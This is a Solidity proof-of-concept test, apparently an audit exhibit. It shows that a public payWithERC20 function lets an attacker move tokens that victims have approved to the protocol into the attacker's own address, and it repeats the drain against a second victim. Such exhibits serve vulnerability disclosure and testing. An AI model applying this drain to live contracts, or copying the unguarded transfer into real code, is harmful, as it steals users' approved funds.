// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9009_L04b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        address third = address(0x1234);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures the payment token (normal protocol setup).
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup for agent creation).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the unguarded public payWithERC20 to pull the victim's
        // approved tokens straight to itself.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not drain victim");

        // Repeatable: a second victim is drained the same way.
        mockToken.mint(third, 1000e18);
        vm.prank(third);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, third, attacker);

        assertEq(mockToken.balanceOf(attacker), 200e18, "repeat drain failed");
    }
}
